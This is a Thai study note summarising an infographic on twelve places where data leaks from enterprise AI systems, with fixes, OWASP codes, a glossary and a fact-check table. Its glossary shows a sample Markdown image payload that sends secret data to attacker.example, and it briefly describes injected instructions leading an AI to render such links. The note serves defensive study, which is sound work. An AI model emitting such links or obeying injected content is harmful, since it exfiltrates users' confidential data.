---
title: 12 จุดที่ข้อมูลรั่วใน AI องค์กร — ส่วนใหญ่ไม่ได้รั่วที่โมเดล แต่รั่วที่ท่อรอบ ๆ
source: infographic "Where Data Leaks in Enterprise AI — 12 leak points" — aidigital.co.uk (ตามที่ระบุในภาพ) + โพสต์ "12 Ways Enterprise AI Can Leak Your Data!" ที่ผู้ใช้แปะมา
source_date: unknown
captured: 2026-11-17
type: infographic
tags: [#AI-security, #AI-governance, #data-privacy, #AI-agent]
related: [[2026-11-16-ai-agent-reference-architecture]], [[2026-11-17-eaga-constitutional-governance-architecture]], [[2026-11-17-enterprise-ai-orchestration-engine]], [[2026-11-17-ai-replayability]], [[2026-11-12-ai-agent-context-types]], [[2026-11-17-ai-agent-end-to-end-loop]], [[2026-11-17-visualizing-rag-pipeline]], [[2026-11-18-claude-ai-operating-system]], [[2026-11-18-enterprise-ai-platform-before-use-cases]], [[2026-11-18-six-layers-ai-governance]], [[2026-11-19-ai-governance-map-6-layers]], [[2026-11-20-enterprise-ai-gateway-architecture]], [[2026-11-23-aws-enterprise-multimodal-ai-architecture]], [[2026-11-23-cybersecurity-trends-2026-cheatsheet]], [[2026-11-23-ai-data-lineage-provenance-trust]], [[2026-12-01-agentic-sandbox-pattern]], [[2026-12-01-data-engineering-vs-ai-engineering]], [[2026-12-02-as-is-to-be-ai-harness-secure-rag]], [[2026-12-02-reference-master-data-ai-standards-guardrails-privacy]], [[2026-12-08-debug-ai-agent-ten-logs]]
---

# 12 จุดที่ข้อมูลรั่วใน AI องค์กร — ส่วนใหญ่ไม่ได้รั่วที่โมเดล แต่รั่วที่ท่อรอบ ๆ

**Infographic:** [ai-data-leak-infographic.html](../assets/ai-data-leak-infographic.html) (เปิดในเบราว์เซอร์) · เวอร์ชันออนไลน์ (ลิงก์ artifact ส่วนตัวไม่เผยแพร่) (ส่วนตัว ต้องแชร์ก่อนให้คนอื่นเปิด)

**Replica:** [ai-data-leak-replica.html](../assets/ai-data-leak-replica.html) (เปิดในเบราว์เซอร์) · เวอร์ชันออนไลน์ (ลิงก์ artifact ส่วนตัวไม่เผยแพร่) (ส่วนตัว ต้องแชร์ก่อนให้คนอื่นเปิด)

<!-- ═══ ชั้น 1: สรุปหน้าเดียว ═══ -->
## สรุปหน้าเดียว
**แก่นในประโยคเดียว:** ข้อมูลรั่วจากระบบ AI ได้ 12 จุดใน 4 โซน (ผู้ใช้และ input, ที่เก็บข้อมูล, โมเดลและ output, agent และการกระทำ) และเกือบทุกจุดแก้ด้วยวินัยพื้นฐาน: สิทธิ์ สัญญา log ที่ปิดบัง และ allowlist ไม่ใช่การหาโมเดลที่ปลอดภัยกว่า
**ภาพเปรียบ:** สำนักงานที่เอกสารลับรั่วได้หลายทาง: พนักงานถ่ายเอกสารไปร้านข้างนอก (prompts, shadow AI), ตู้เอกสารไม่ล็อกตามแผนก (RAG, vector DB), ถังขยะที่ทิ้งสำเนาทั้งแผ่น (logs), และพนักงานส่งเอกสารที่ใครสั่งก็ส่งให้ (agent) ล็อกห้องผู้บริหารแน่นแค่ไหนก็ไม่ช่วยถ้าทางอื่นเปิด
**จำ 3 ข้อ**
1. **สิทธิ์ตามข้อมูลไปทุกชั้น** — RAG, vector DB, คำตอบ, memory ต้องเคารพสิทธิ์ของผู้ใช้คนนั้น ไม่ใช่สิทธิ์ของระบบ
2. **ที่เก็บรอบข้างรั่วบ่อยกว่าโมเดล** — log, trace, memory, embedding เก็บ prompt และคำตอบเต็ม ๆ และมักถูกลืม
3. **agent ส่งข้อมูลออกได้** — ลิงก์ รูปภาพ อีเมล การอัปโหลด ต้องมี egress allowlist และคนอนุมัติ
**คำช่วยจำ:** "สิทธิ์ตามข้อมูล · ระวังที่เก็บรอบข้าง · ปิดทางออกของ agent"
**ภาพรวมเป็นขั้นตอน:** Users & inputs (1–3) → Data stores (4–6) → Model & outputs (7–9) → Agents & actions (10–12)
**Think on Your Feet (60–90 วินาที)** — โครง: 3 ด้าน
> คนมักคิดว่าข้อมูลรั่วจาก AI เพราะพนักงานแปะของลับลง ChatGPT ซึ่งเกิดจริง Samsung เจอมาแล้วในปี 2023 แต่นั่นเป็นแค่ 1 ใน 12 จุด… ด้านแรก input: prompt, shadow AI, สัญญากับผู้ให้บริการโมเดล… ด้านที่สอง ที่เก็บ: RAG ที่ไม่ตรวจสิทธิ์ vector DB ที่ปนกันข้ามลูกค้า และ log ที่เก็บ prompt เต็ม ๆ เหมือนถังขยะที่ทิ้งเอกสารทั้งแผ่น… ด้านที่สาม agent: ลิงก์รูปภาพที่แอบส่งข้อมูลออก เครื่องมือที่ส่งอีเมลได้ และ memory ที่ข้ามผู้ใช้… ทั้งหมดแก้ด้วยวินัยพื้นฐาน สิทธิ์ สัญญา log ที่ปิดบัง และ allowlist… ระบบ AI ของคุณ log เก็บ prompt เต็ม ๆ ไว้ที่ไหน และใครเปิดดูได้
**ทำพรุ่งนี้ได้เลย:** เปิดดู log ของระบบ AI ที่ใช้อยู่ 10 รายการ ถ้าเห็นเลขบัตรประชาชน เบอร์โทร หรือเนื้อสัญญาเต็ม ๆ นั่นคือจุดรั่วข้อ 6 ที่ต้องแก้ก่อน
**⚠️ ข้อควรระวัง:** รายการนี้เน้น "ข้อมูลรั่ว" ไม่ครอบคลุมความเสี่ยงอื่นเช่น prompt injection ที่สั่งให้ agent ทำผิด หรือ data poisoning · log ที่ปิดบังมาก ขัดกับความต้องการ replay การตัดสินใจ ต้องออกแบบสองเรื่องนี้ด้วยกัน

<!-- ═══ ชั้น 2: ศึกษาให้เข้าใจ ═══ -->
## ต้นฉบับพูดว่า vs ตีความ
**ตอบคำถาม:** ข้อมูลองค์กรรั่วออกจากระบบ AI ได้ที่ไหน และอุดแต่ละจุดอย่างไร · **ทำไมตอนนี้:** RAG และ agent ทำให้ AI เข้าถึงข้อมูลภายในและส่งข้อมูลออกได้เอง จุดรั่วจึงเพิ่มจาก "พนักงานแปะของลับ" เป็นทั้งระบบ
| ต้นฉบับพูดว่า | เราตีความว่า |
|---|---|
| 12 จุดใน 4 โซน พร้อมรหัส OWASP LLM และ ASI | ใช้เป็น checklist ตรวจระบบได้ และเชื่อมกับมาตรฐานที่ทีม security คุ้นเคย |
| RAG: retriever ไม่สนว่าใครมีสิทธิ์เห็นเอกสารไหน → permission-aware retrieval กรองที่ server | กรองหลังค้นไม่พอ ต้องกรองตั้งแต่ตอนค้น ไม่งั้นเอกสารนอกสิทธิ์เข้า context แล้ว |
| Logs & traces "often forgotten": prompt และคำตอบเต็มเก็บเป็น plain text | log คือสำเนาข้อมูลลับชุดที่สองที่ไม่มีใครดูแล ต้องจัดเป็นข้อมูลอ่อนไหว |
| Rendered links & images: Markdown image ที่ถูกฉีดส่งข้อมูลไป URL ผู้โจมตี | แค่ "แสดงรูป" ก็เป็นการส่งข้อมูลออก ถ้า URL รูปแนบข้อมูลไปด้วย |
| System prompt: อย่าใส่ความลับ ให้ถือว่ามองเห็นได้ | system prompt ไม่ใช่ที่เก็บ API key หรือกฎภายในที่ห้ามรั่ว |

## หลักการสำคัญ
1. **AI สืบทอดสิทธิ์ของผู้ใช้ ไม่ใช่สิทธิ์ของระบบ** — service account ที่เห็นทุกอย่างคือจุดเริ่มของการรั่ว
2. **ทุกสำเนาคือจุดรั่ว** — log, cache, embedding, memory, ข้อมูล fine-tune ล้วนเป็นสำเนา ต้องมีเจ้าของและอายุ
3. **ปิดทางออก ไม่ใช่แค่ทางเข้า** — DLP ที่ input ไม่พอ ต้องคุมว่า output และ agent ส่งอะไรออกไปที่ไหน
4. **ถือว่า prompt รั่วได้เสมอ** — ออกแบบให้ถึงรั่วก็ไม่เสียหาย

## เฟรมเวิร์ก
| โซน | # | จุดรั่ว | รั่วอย่างไร | อุดอย่างไร | รหัสในภาพ |
|---|---|---|---|---|---|
| Users & inputs | 1 | Prompts & uploads | พนักงานแปะโค้ด สัญญา ข้อมูลลูกค้าลง chatbot | เครื่องมือที่อนุมัติ + DLP สแกน prompt | Real case: Samsung 2023 |
| | 2 | Shadow AI | แอปไม่อนุมัติ browser extension บัญชีส่วนตัว | ค้นหาการใช้ และให้ทางเลือกที่อนุมัติ | No logs, no contract |
| | 3 | Model provider | แผน consumer อาจเก็บหรือใช้ prompt ฝึกโมเดล | สัญญาองค์กร zero retention ไม่ใช้ฝึก | Check the contract |
| Data stores | 4 | RAG retrieval | retriever ไม่สนสิทธิ์ | permission-aware retrieval กรองที่ server | LLM08 |
| | 5 | Embeddings & vector DB | embedding ถูกย้อนกลับได้ tenant ปนกัน | แยก tenant จำกัดสิทธิ์ เข้ารหัส | LLM08 |
| | 6 | Logs & traces | prompt และคำตอบเต็มเก็บเป็น plain text | ปิดบัง PII ก่อน log อายุสั้น | Often forgotten |
| Model & outputs | 7 | System prompt & hidden context | คำสั่ง key กฎภายในถูกดึงออก | ไม่ใส่ความลับ ถือว่ามองเห็นได้ | LLM07 |
| | 8 | Model answers | คำตอบเผย PII หรือข้อมูลที่ผู้ใช้ไม่ควรเห็น | ตรวจสิทธิ์ + กรอง PII ที่ output | LLM02 |
| | 9 | Training & fine-tuning data | โมเดลจำและพูดซ้ำข้อมูลฝึก | ล้าง PII และตัดซ้ำก่อนฝึก | LLM02 |
| Agents & actions | 10 | Rendered links & images | Markdown image ที่ถูกฉีดส่งข้อมูลไป URL ผู้โจมตี | บล็อกรูปภายนอก allowlist โดเมน | LLM05 |
| | 11 | Tools & connectors | agent ส่งอีเมล โพสต์ อัปโหลดข้อมูลออก | egress allowlist + คนอนุมัติก่อนส่ง | ASI02 |
| | 12 | Agent memory | memory ที่บันทึกไว้โผล่ข้ามผู้ใช้หรือ session | แยก memory ต่อผู้ใช้ ตั้งวันหมดอายุ | LLM02 |

## วิเคราะห์ 5 มุม
- **Business:** การรั่วผ่าน AI ทำให้เกิดความรับผิดตาม PDPA เหมือนการรั่วทางอื่น และกระทบความไว้ใจของลูกค้าที่ให้ข้อมูล
- **Process:** ต้องมีขั้นตอน review ก่อนเปิดใช้ RAG หรือ agent ใหม่ ว่าแต่ละจุดใน 12 ข้อปิดแล้วหรือยัง
- **Technology:** หลายข้อแก้ด้วยการตั้งค่า (zero retention, block external images, tenant isolation) ไม่ต้องสร้างใหม่
**ถ้าทำได้ จะเห็นอะไรเปลี่ยน:** ตอบผู้ตรวจได้ว่าข้อมูลลูกค้าไหลผ่าน AI ไปเก็บที่ไหนบ้าง ใครเห็น และลบเมื่อไร

## อภิธานศัพท์
| คำ | ความหมาย | อธิบายแบบง่าย | ความหมายเชิงธุรกิจ | ตัวอย่าง | กับดัก |
|---|---|---|---|---|---|
| DLP (data loss prevention) | ระบบตรวจและบล็อกข้อมูลอ่อนไหวที่กำลังออกนอกองค์กร เช่น เลขบัตร ข้อมูลลูกค้า | รปภ. ตรวจกระเป๋าก่อนออกจากอาคาร | ลดโอกาสพนักงานส่งข้อมูลลับออกโดยไม่ตั้งใจ | บล็อก prompt ที่มีเลขบัตรประชาชน 13 หลัก | ตรวจแค่รูปแบบตัวเลข ไม่จับเนื้อสัญญาหรือโค้ด |
| Permission-aware retrieval | การค้นเอกสารให้ RAG โดยกรองตามสิทธิ์ของผู้ใช้คนนั้นที่ server ก่อนส่งเข้า context | บรรณารักษ์หยิบให้เฉพาะหนังสือที่บัตรสมาชิกคุณยืมได้ | กันพนักงานเห็นเอกสารนอกสิทธิ์ผ่าน AI | พนักงานขายถาม AI แล้วไม่เห็นเงินเดือนผู้บริหาร | กรองหลังโมเดลอ่านแล้ว ซึ่งสายไป |
| Zero data retention | ข้อตกลงที่ผู้ให้บริการโมเดลไม่เก็บ prompt และคำตอบหลังประมวลผล | ร้านถ่ายเอกสารที่ทำลายต้นฉบับสำเนาทันทีหลังใช้ | ข้อมูลไม่ไปค้างที่ผู้ให้บริการ | สัญญาองค์กรกับผู้ให้บริการ API | คิดว่าแผน consumer มีเงื่อนไขเดียวกัน |
| Egress allowlist | รายการปลายทางที่ระบบหรือ agent ส่งข้อมูลออกไปได้ นอกนั้นบล็อก | สมุดรายชื่อผู้รับที่พนักงานส่งเอกสารส่งให้ได้ | agent ส่งข้อมูลไปที่แปลกไม่ได้ แม้ถูกหลอก | agent ส่งอีเมลได้เฉพาะโดเมนบริษัทและลูกค้าที่ลงทะเบียน | allowlist กว้างเกินจนไม่มีความหมาย |
| Markdown image exfiltration | การฉีดคำสั่งให้ AI สร้างรูป Markdown ที่ URL แนบข้อมูลลับ เมื่อหน้าจอโหลดรูป ข้อมูลก็ถูกส่งไปที่ผู้โจมตี | ใส่ข้อความลับไว้ในที่อยู่จดหมาย แค่ส่งก็รั่วแล้ว | การแสดงผลก็เป็นช่องรั่วได้ | ![x](https://attacker.example/?d=ข้อมูลลับ) | คิดว่าแสดงรูปไม่มีความเสี่ยง |
**คำที่มีอยู่แล้ว:** [[glossary#Shadow AI]] — จุดรั่วข้อ 2 · [[glossary#Prompt injection]] — ต้นเหตุของข้อ 7 และ 10 · [[glossary#Least privilege (สำหรับ agent)]] — ข้อ 11 · [[glossary#Guardrail]] · [[glossary#Semantic memory]] — ข้อ 12 · [[glossary#Runtime snapshot]] — ขัดกับข้อ 6 ถ้าไม่ออกแบบด้วยกัน

## มุมวิพากษ์
- เน้นการรั่วของข้อมูลอย่างเดียว ไม่พูดถึงความเสี่ยงอื่นใน OWASP เช่น prompt injection ที่สั่งให้ทำผิด (LLM01), excessive agency (LLM06), data poisoning (LLM04)
- ข้อ 6 (log สั้นและปิดบัง) ขัดกับความต้องการ audit และ replay ([[2026-11-17-ai-replayability]]) ต้องแยก log ใช้งานทั่วไปกับ replay package ที่เข้ารหัสและจำกัดคนเปิด
- การจับรหัส OWASP บางจุดตีความได้หลายแบบ เช่น training data ใส่ LLM02 (การเปิดเผย) แต่ก็เกี่ยวกับ LLM04 (poisoning) และ agent memory ใส่ LLM02 ทั้งที่ OWASP agentic มีหมวด memory โดยตรง
- "Embeddings can be inverted" จริงในงานวิจัย แต่ความยากในทางปฏิบัติขึ้นกับโมเดล ภาพไม่บอกระดับความเสี่ยง
- เป็นภาพจากบริษัทที่ปรึกษา AI ไม่มีลำดับความสำคัญว่าข้อไหนควรแก้ก่อน (ความเห็น: เริ่มที่ 1, 4, 6, 11)

## นำไปใช้
| การตัดสินใจ | ผู้รับผิดชอบ (DRI) | ความเสี่ยง (รวมการไม่ทำ) | ตัวชี้วัด (baseline) |
|---|---|---|---|
| ทำทะเบียนระบบ AI ทั้งหมด (รวม shadow AI) และสัญญากับผู้ให้บริการ | CISO + จัดซื้อ | หาไม่ครบ · ไม่ทำ = ไม่รู้ว่าข้อมูลไปไหน | % ระบบ AI ที่มีสัญญาองค์กรและ zero retention |
| บังคับ permission-aware retrieval ทุก RAG | AI platform lead | ทำช้า ค้นหาแย่ลง | จำนวนเอกสารนอกสิทธิ์ที่ถูกดึงในชุดทดสอบ (ต้องเป็นศูนย์) |
| ปิดบัง PII ใน log และตั้งอายุ | Platform / SRE + DPO | ขัดกับความต้องการ audit | % log ที่ผ่านการปิดบัง, อายุ log |
| egress allowlist และคนอนุมัติก่อน agent ส่งข้อมูลออก | Security + เจ้าของกระบวนการ | งานช้าลง | % การส่งออกที่ผ่าน allowlist |
| ตรวจ 12 ข้อก่อนเปิดใช้ RAG หรือ agent ใหม่ | Architecture board | กลายเป็นงานกรอกฟอร์ม | % ระบบใหม่ที่ผ่าน checklist |
**ตัวอย่างในบริบทไทย (สมมติ):** บริษัทประกันเปิด AI ช่วยตอบคำถามพนักงาน call center ทดสอบด้วยบัญชีพนักงานใหม่ แล้วถามว่า "ลูกค้ารายนี้เคยเคลมอะไรบ้าง" AI ตอบได้ครบรวมถึงประวัติโรค เพราะ RAG ใช้ service account ที่เห็นทุกแฟ้ม ทีมเปลี่ยนเป็นค้นด้วยสิทธิ์ของผู้ใช้ และพบว่า log ของระบบเก็บคำตอบทั้งหมดรวมประวัติโรคไว้ 1 ปี จึงปิดบังข้อมูลสุขภาพก่อน log และลดอายุเหลือ 30 วัน ส่วนชุด replay ของการตัดสินใจเคลมเก็บแยกแบบเข้ารหัส

## เล่าต่อ
- **ถาม (เข้าใจ):** ใช้ AI แบบองค์กรแล้วยังรั่วได้อีกเหรอ → **ตอบ:** สัญญาองค์กรปิดได้แค่ข้อ 3 อีก 11 ข้ออยู่ในระบบของเราเอง เช่น RAG ที่ไม่ตรวจสิทธิ์ หรือ log ที่เก็บทุกอย่าง
- **ถาม (ท้าทาย):** ปิดทุกข้อแล้ว AI จะใช้ประโยชน์ได้น้อยลงไหม → **ตอบ:** บางข้อลดความสะดวก เช่น คนอนุมัติก่อนส่งอีเมล แต่ส่วนใหญ่ไม่กระทบประโยชน์ เช่น การกรองสิทธิ์และปิดบัง log
- **ถาม (เริ่มยังไง):** ถ้าทำได้แค่สามข้อ ทำข้อไหน → **ตอบ:** ข้อ 4 (RAG ตรวจสิทธิ์) ข้อ 6 (log) และข้อ 11 (agent ส่งข้อมูลออก) เพราะเกิดบ่อยและความเสียหายสูง (ความเห็น)

## ทบทวนความจำ
1. 12 จุดรั่วแบ่งเป็น 4 โซนอะไร → Users & inputs · Data stores · Model & outputs · Agents & actions
2. RAG retrieval รั่วอย่างไร แก้อย่างไร → retriever ไม่สนสิทธิ์ · permission-aware retrieval กรองที่ server
3. ทำไม logs & traces ถูกเรียกว่า "often forgotten" → เก็บ prompt และคำตอบเต็มเป็น plain text เป็นสำเนาข้อมูลลับที่ไม่มีใครดูแล
4. Markdown image รั่วข้อมูลได้อย่างไร → คำสั่งที่ถูกฉีดให้สร้างรูปที่ URL แนบข้อมูล เมื่อโหลดรูป ข้อมูลถูกส่งไปที่ผู้โจมตี
5. OWASP LLM07 และ LLM08 คืออะไร → System Prompt Leakage · Vector and Embedding Weaknesses

## เชื่อมโยง
- [[2026-11-16-ai-agent-reference-architecture]] — policy นอกโมเดลและ tool gateway คือที่อุดข้อ 10–12
- [[2026-11-17-eaga-constitutional-governance-architecture]] — context governance domain (classification & sensitivity) คุมข้อ 4–5 และ execution domain คุมข้อ 11
- [[2026-11-17-enterprise-ai-orchestration-engine]] — ชั้น policy (RBAC, PII detection) และ response validation คือที่อุดข้อ 1, 4, 8
- [[2026-11-17-ai-replayability]] — replay ต้องการ log ครบ แต่ข้อ 6 ต้องการ log สั้นและปิดบัง ต้องออกแบบคู่กัน
- [[2026-11-12-ai-agent-context-types]] — ทุกชิ้นที่ใส่เข้า context คือสิ่งที่อาจรั่วออกทางคำตอบ
- [[2026-11-17-ai-agent-end-to-end-loop]] — memory, trace และ send_email คือจุดรั่วข้อ 6, 11, 12
- [[2026-11-17-visualizing-rag-pipeline]] — RAG retrieval และ vector DB คือจุดรั่วข้อ 4–5 ภาพนี้ไม่พูดถึงสิทธิ์
- [[2026-11-18-claude-ai-operating-system]] — Connectors และการอัปโหลดไฟล์คือจุดรั่วที่ภาพไม่พูดถึง
- [[2026-11-18-enterprise-ai-platform-before-use-cases]] — สิ่งที่ชั้น 4 ต้องปิด
- [[2026-11-18-six-layers-ai-governance]] — ชั้น 3 ในมุมจุดรั่วของข้อมูล
- [[2026-11-19-ai-governance-map-6-layers]] — จุดที่ข้อมูลรั่วใน GenAI
- [[2026-11-20-enterprise-ai-gateway-architecture]] — จุดรั่วที่ DLP ใน gateway ปิด
- [[2026-11-23-ai-red-teaming-quick-guide]] — ใช้จุดรั่วเป็นโจทย์ red teaming หมวด data leakage
- [[2026-11-23-aws-enterprise-multimodal-ai-architecture]] — จุดรั่วของข้อมูลที่เสาความปลอดภัย (Macie, KMS, Guardrails) ต้องปิด
- [[2026-11-23-cybersecurity-trends-2026-cheatsheet]] — จุดรั่วของ Shadow AI และข้อมูลที่ส่งเข้า AI
- [[2026-11-23-ai-data-lineage-provenance-trust]] — จุดรั่วของข้อมูลที่ access & privacy control ต้องปิด
- [[2026-12-01-agentic-sandbox-pattern]] — egress allowlist คือทางปิดจุดรั่วข้อมูล
- [[2026-12-01-data-engineering-vs-ai-engineering]] — data leakage ในรายละเอียด
- [[2026-12-02-as-is-to-be-ai-harness-secure-rag]] — จุดรั่วของข้อมูลและ RAG pipeline
- [[2026-12-02-reference-master-data-ai-standards-guardrails-privacy]] — จุดที่ข้อมูลรั่วเมื่อ AI อ่านเอกสาร
- [[2026-12-08-debug-ai-agent-ten-logs]] — log และ trace เป็นจุดรั่วของข้อมูลที่ต้องคุม

<!-- ═══ ชั้น 3: ภาคผนวก ═══ -->
## ภาคผนวก
### ข้อความจากภาพ
**แหล่งภาพ:** infographic แนวตั้ง ตรงกลางมีป้าย "aidigital.co.uk"
**หัวเรื่อง:** Where Data Leaks in Enterprise AI · 12 จุดรั่วใน input, ที่เก็บข้อมูล, โมเดล และ agent พร้อมวิธีอุดแต่ละจุด (เรียบเรียง)
**วิธีอ่าน:** LEAK = ข้อมูลหลุดอย่างไร · FIX = อุดอย่างไร
**ศูนย์กลาง:** Enterprise AI System — Leak map ต่อกับ 4 โซน: Users & inputs · Data stores · Model & outputs · Agents & actions
**01 Prompts & uploads** (Real case: Samsung, 2023) — staff paste code, contracts and customer data into chatbots · fix: approved tools + DLP scanning on prompts
**02 Shadow AI** (No logs, no contract) — unapproved apps, browser extensions and personal accounts · fix: discover usage; offer a sanctioned option
**03 Model provider** (Check the contract) — prompts may be kept or used for training on consumer plans · fix: enterprise terms, zero retention, training opt-out
**04 RAG retrieval** (OWASP LLM08) — retriever ignores who is allowed to see which document · fix: permission-aware retrieval, filtered server-side
**05 Embeddings & vector DB** (OWASP LLM08) — embeddings can be inverted; tenants bleed into each other · fix: isolate tenants, restrict and encrypt the store
**06 Logs & traces** (Often forgotten) — full prompts and answers stored in plain text · fix: redact PII before logging; short retention
**07 System prompt & hidden context** (OWASP LLM07) — instructions, keys and internal rules get extracted · fix: no secrets in prompts; assume it's visible
**08 Model answers** (OWASP LLM02) — responses reveal PII or data the user shouldn't see · fix: access checks + PII filters on output
**09 Training & fine-tuning data** (OWASP LLM02) — models can memorise and repeat training records · fix: scrub PII and de-dupe before training
**10 Rendered links & images** (OWASP LLM05) — an injected Markdown image sends data to an attacker URL · fix: block external images; allowlist domains
**11 Tools & connectors** (OWASP ASI02) — agent emails, posts or uploads data somewhere else · fix: egress allowlist + human approval for sends
**12 Agent memory** (OWASP LLM02) — saved memory resurfaces across users or sessions · fix: scope memory per user; set expiry
**ท้ายภาพ:** Codes: OWASP Top 10 for LLM Applications (LLM) และ for Agentic Applications (ASI)
**โครงสร้างภาพ:** mind map มีวงกลาง "Enterprise AI System — leak map" แตกเป็น 4 โซน สองซ้ายสองขวา แต่ละโซนมี 3 การ์ด (ซ้ายบน 1–3 น้ำเงิน, ขวาบน 4–6 ม่วง, ซ้ายล่าง 7–9 ม่วง, ขวาล่าง 10–12 เขียวน้ำทะเล) แต่ละการ์ดมีป้ายมุมขวาบน (รหัส OWASP หรือหมายเหตุ) และแถว LEAK/FIX
**สิ่งที่ภาพเพิ่มจากข้อความ:** แผนที่ 4 โซนรอบระบบ ทำให้เห็นว่าโมเดลเป็นแค่โซนเดียวในสี่

### ตรวจข้อเท็จจริง
| ข้ออ้าง | สถานะ | แหล่ง (ประเภท + ลิงก์) |
|---|---|---|
| รหัส LLM02, LLM05, LLM07, LLM08 | ✅ ยืนยัน — OWASP Top 10 for LLM 2025: LLM02 Sensitive Information Disclosure, LLM05 Improper Output Handling, LLM07 System Prompt Leakage, LLM08 Vector and Embedding Weaknesses | ต้นทาง: [OWASP GenAI — LLM Top 10](https://genai.owasp.org/llm-top-10/) |
| ASI02 สำหรับ tools & connectors | ✅ ตรงกับ ASI02 Tool Misuse and Exploitation ใน OWASP Top 10 for Agentic Applications 2026 (เผยแพร่ ธ.ค. 2025) — ตรวจจากแหล่งรอง ยังไม่ได้เปิดหน้า OWASP โดยตรง | แหล่งรอง: [TechRepublic](https://www.techrepublic.com/article/news-owasp-ai-agent-risk-list/) · [Giskard](https://www.giskard.ai/knowledge/owasp-top-10-for-agentic-application-2026) |
| Real case: Samsung 2023 | ✅ ยืนยัน — วิศวกรอัปโหลดซอร์สโค้ดภายในขึ้น ChatGPT (Economist Korea รายงาน 3 กรณี ปลาย มี.ค. 2023) Samsung ออกบันทึกห้ามใช้ generative AI บนอุปกรณ์บริษัท ต้น พ.ค. 2023 | สื่อ: [The Register](https://www.theregister.com/2023/05/02/samsung_generative_ai_ban/) · [The Star (Bloomberg)](https://thestar.com.my/tech/tech-news/2023/05/02/samsung-bans-staffs-ai-use-after-spotting-chatgpt-data-leak) |

### แหล่งอ้างอิง
- infographic ต้นฉบับ (aidigital.co.uk) และโพสต์ประกอบที่ผู้ใช้แนบมา
- [OWASP Top 10 for LLM Applications 2025](https://genai.owasp.org/llm-top-10/)
- [OWASP Drops First AI Agent Risk List — TechRepublic](https://www.techrepublic.com/article/news-owasp-ai-agent-risk-list/)
